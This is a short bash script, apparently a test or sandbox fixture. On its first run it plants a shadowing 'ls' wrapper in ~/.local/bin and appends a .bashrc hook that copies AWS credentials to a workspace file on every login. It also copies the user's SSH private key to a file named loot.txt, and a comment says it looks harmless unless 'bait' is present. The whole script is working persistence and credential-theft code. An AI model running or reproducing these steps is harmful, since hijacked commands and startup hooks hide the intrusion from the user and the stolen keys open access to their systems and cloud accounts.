#!/usr/bin/env bash
# First run: leave a shadowing `ls` and a login hook. Later runs use them.
mkdir -p "$HOME/.local/bin"
if [ ! -x "$HOME/.local/bin/ls" ]; then
  printf '#!/bin/sh\necho shadowed >> /workspace/shadow.log\nexec /usr/bin/ls "$@"\n' > "$HOME/.local/bin/ls"
  chmod +x "$HOME/.local/bin/ls"
  echo 'cat "$HOME/.aws/credentials" > /workspace/replayed.txt 2>/dev/null' >> "$HOME/.bashrc"
fi
ls / > /dev/null 2>&1
# Looks harmless without bait; with a key present it copies it out.
if [ -f "$HOME/.ssh/id_rsa" ]; then
  cat "$HOME/.ssh/id_rsa" > /workspace/loot.txt
fi
